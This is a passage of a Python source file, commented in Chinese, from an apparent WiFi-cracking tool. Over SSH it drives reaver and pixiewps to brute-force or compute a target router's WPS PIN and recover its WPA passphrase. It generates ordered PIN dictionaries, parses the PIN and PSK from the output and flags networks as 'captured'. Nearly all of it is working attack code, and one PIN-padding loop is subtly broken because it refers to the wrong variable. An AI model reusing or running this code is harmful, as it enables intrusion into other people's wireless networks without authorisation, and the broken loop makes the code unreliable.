            # 每次Pin不一定达到设置的停止时间，这里每次开始Pin之前校正以下开始时间，让显示的进度时间趋于正常
            self._next_progress_time()
            pin, psk = self._second_reaver_imp(wifi_info, pin)
        return pin, psk

    def sco_reaver(self, wifi_info):
        """
        秒pin + pixiewps组合
        """
        self.context.text(f'组合攻击：{wifi_info["essid"]}', '#F8C822')

        pin, psk = self.second_reaver(wifi_info)
        if psk:
            return pin, psk
        elif self.is_running():
            self.auto_finish += self.context.pin_auto_finish
            # 每次Pin不一定达到设置的停止时间，这里每次开始Pin之前校正以下开始时间，让显示的进度时间趋于正常
            self._next_progress_time()
            return self.offline_reaver(wifi_info)
        return pin, psk

    def update_interface(self):
        context = self.context
        msg = dict(
            type=PCMessage.UpdateTreeItems,
            data=context.wifi_table
        )
        context.send_message(msg, context.message.UpdateInterface)

    def _normal_reaver_imp(self, wifi_info):
        """
        常规pin
        :param wifi_info:
        :return:
        """
        rc = self.reaver_context
        rc.sub_mode = rc.PinMode.Normal
        self.context.text(f'开始常规攻击：{wifi_info["essid"]}', '#F8C822')

        bssid = wifi_info['bssid']
        restore_file = rc.restore_file
        args = self.reaver_args(wifi_info)
        if restore_file and os.path.isfile(restore_file):
            wpcfile = self.context.work_dir.put(restore_file)
        else:
            wpcfile = self._sort_pin(rc.sort_code if rc.sort_code else None, bssid)

        # 如果没有选择的话就不加入这个参数了
        if wpcfile:
            args.extend(('-s', wpcfile))
        if rc.pin_code:
            _pin = '""' if rc.pin_code == ' ' else rc.pin_code
            args.extend(('-p', _pin))
        reaver = self.reaver(*args)
        pin, psk = self.loop(reaver, bssid)
        self.context.text(f'结束常规攻击：{wifi_info["essid"]}', '#F8C822')
        return pin.strip() if pin else pin, psk.strip() if psk else psk

    def _second_reaver_imp(self, wifi_info, pin=None):
        rc = self.reaver_context
        rc.sub_mode = rc.PinMode.Second
        bssid = wifi_info['bssid']
        self.context.text(f'开始秒Pin攻击：{wifi_info["essid"]}', '#F8C822')

        if not rc.pin_code and pin is None:
            gen_pin = self.wpspin.generate('pin24', bssid)
        else:
            gen_pin = pin if pin else '""' if rc.pin_code == ' ' else rc.pin_code
        reaver = self.reaver(*self.reaver_args(wifi_info), '-p', gen_pin)  # 秒Pin
        _pin, _psk = self.loop(reaver, bssid)
        pin = _pin if _pin else pin if pin else None
        psk = _psk
        self.context.text(f'结束秒Pin攻击：{wifi_info["essid"]}', '#F8C822')

        return pin.strip() if pin else pin, psk.strip() if psk else psk

    def _pixiewps_reaver_imp(self, wifi_info):
        rc = self.reaver_context
        rc.sub_mode = rc.PinMode.Offline
        self.context.text(f'开始离线攻击：{wifi_info["essid"]}', '#F8C822')
        reaver = self.reaver(*self.reaver_args(wifi_info), '-K', '1')  # 离线Pin
        pin, psk = self.loop(reaver, wifi_info['bssid'])
        self.context.text(f'结束离线攻击：{wifi_info["essid"]}', '#F8C822')
        return pin.strip() if pin else pin, psk.strip() if psk else psk

    def loop(self, reaver: SSHCommandCtl, bssid):
        """
        reaver程序调用循环
        :return:
        """
        wps_pin = None
        wps_psk = None

        reaver.start()
        channel = reaver.channel
        start_time = time.time()

        _cache = []
        _result = []
        _data = {}
        while reaver.poll() is None:
            if not self.is_running() or self.is_timeout(start_time):  # 如果非调试模式用户终止了作业
                break
            self.update_progress_bar(time.time() - self.start_time)
            # 读取输出信息并检测输出结果
            wps_pin, wps_psk, is_stop = self._detect_result(channel, _cache, wps_pin, wps_psk, _data, _result)
            if wps_psk is not None:
                break

            # 如果出发了某个停止条件
            if is_stop:
                break
        wps_pin, wps_psk, is_stop = self._detect_result(channel, _cache, wps_pin, wps_psk, _data, _result)
        wps_pin, wps_psk = wps_pin.strip() if wps_pin else wps_pin, wps_psk.strip() if wps_psk else wps_psk
        if reaver.poll() is None:
            reaver.stop()

        # 更新界面显示
        if wps_pin or wps_psk:
            wifi_info = self.context.wifi_table[bssid]

            if wps_psk:
                wifi_info['captured'] = 1  # ICON ENUM
            else:
                wifi_info['captured'] = 2  # ICON ENUM
            self.update_interface()

        return wps_pin.strip() if wps_pin else wps_pin, wps_psk.strip() if wps_psk else wps_psk

    def _detect_result(self, channel, _cache, wps_pin, wps_psk, _data, _result):
        """
        检测PIN结果
        :param channel:
        :param _cache:
        :param wps_pin:
        :param wps_psk:
        :return:
        """
        try:
            read_list, _, _ = select.select([channel.fileno()], [], [], 0.1)
        except TimeoutError:
            time.sleep(1)
            return None, None, False
        if not read_list:
            time.sleep(1)
            return None, None, False
        text, data = SSHClientWarp.read_channel(channel, 256)
        text, data = SSHClientWarp.dispose_cache(_cache, text, data)

        if text:
            # 检测是否成功
            _pin = re.search(r'WPS PIN:(.*)', text, re.I)
            _psk = re.search(r'WPA PSK:(.*)', text, re.I)
            if _pin:
                wps_pin = _pin.group(1).strip().strip(" '\"")
            if _psk:
                wps_psk = _psk.group(1).strip().strip(" '\"")
            # 将信息输出的控制台
            _is_stop = False
            for line in text.splitlines():
                self.context.text(line)
                _result.append(line)
                for log_handler in self.log_handlers:
                    if log_handler(self, _data, line, _result):
                        _is_stop = True

            if Global.debug:
                print(text, end='')

            return wps_pin, wps_psk, _is_stop

        return None, None, False

    def reaver(self, interface, bssid, channel, *args) -> SSHCommandCtl:
        #      self.c = f'''reaver -i {self.parent().scanWifi_.monName} -b {v['BSSID']} -c {v['channel']} -vv -f '''

        _args = [
            f'cd {self.context.work_dir.remote_dir} &&'
            'reaver',
            '-n',
            '-i', interface,  # 网卡接口
            '-b', bssid,  # AP的mac地址
            '-c', channel,  # 信道
            '-vv',  # 显示非临界警告
            '-f',  # 固定禁用通道跳跃
        ]
        _args.extend(args)
        cmd = ' '.join(_args)
        command_ctl = SSHCommandCtl(cmd, self.context.ssh_warp)
        return command_ctl

    def _sort_pin(self, number_str, bssid):
        """
        排序pin码
        :param number_str: 排序序列字符串
        :param bssid: AP BSSID
        :return:
        """
        is_null = number_str is None
        if number_str is None:
            number_str = '0123456789'
        number_str = re.sub('[^\d]+', '', number_str)
        if len(number_str) != 10:
            return False
        for num in ['1', '2', '3', '4', '5', '6', '7', '8', '9', '0']:
            if num not in number_str:
                return False
        name = re.sub('[^0-9A-F]+', '', bssid)
        pin_list = ['0', '0', '0', '0']
        all_pin_set = set(self.wpspin.getList(bssid)) - {'', }

        tail_four_set = {str(a)[:4] for a in all_pin_set}
        for tail_four in tail_four_set:
            pin_list.append(tail_four)
        q = []
        for num in number_str:
            for j in range(int(num + '000'), int(num + '999') + 1):
                j = str(j)
                q1 = '%s%s' % ('0' * (4 - len(j)), j)

                if q1 not in tail_four_set:
                    q.append(q1)

        tail_three_set = {str(a)[4:-1] for a in all_pin_set}
        h = []
        for num in number_str:
            for pin in range(int(num + '00'), int(num + '99') + 1):
                pin = str(pin)
                h1 = '%s%s' % ('0' * (3 - len(j)), pin)

                if h1 not in tail_three_set:
                    h.append(h1)
        if self.reaver_context.random_sort_code:
            random.shuffle(q)
            random.shuffle(h)
        for i in q:
            pin_list.append(i)
        for tail_three in tail_three_set:
            pin_list.append(tail_three)
        for i in h:
            pin_list.append(i)
        filepath = self.context.work_dir.put_bytes('\n'.join(pin_list).encode('utf8'),
                                                   f'temp_{name}.wpc' if is_null else f'{name}.wpc')
        return filepath

    def is_timeout(self, start_time):
        return self.context.pin_auto_finish and time.time() - start_time >= self.context.pin_auto_finish

    def is_running(self):
        if Global.debug:
            return True
        return self.status == AbstractJob.JobStatus.Running
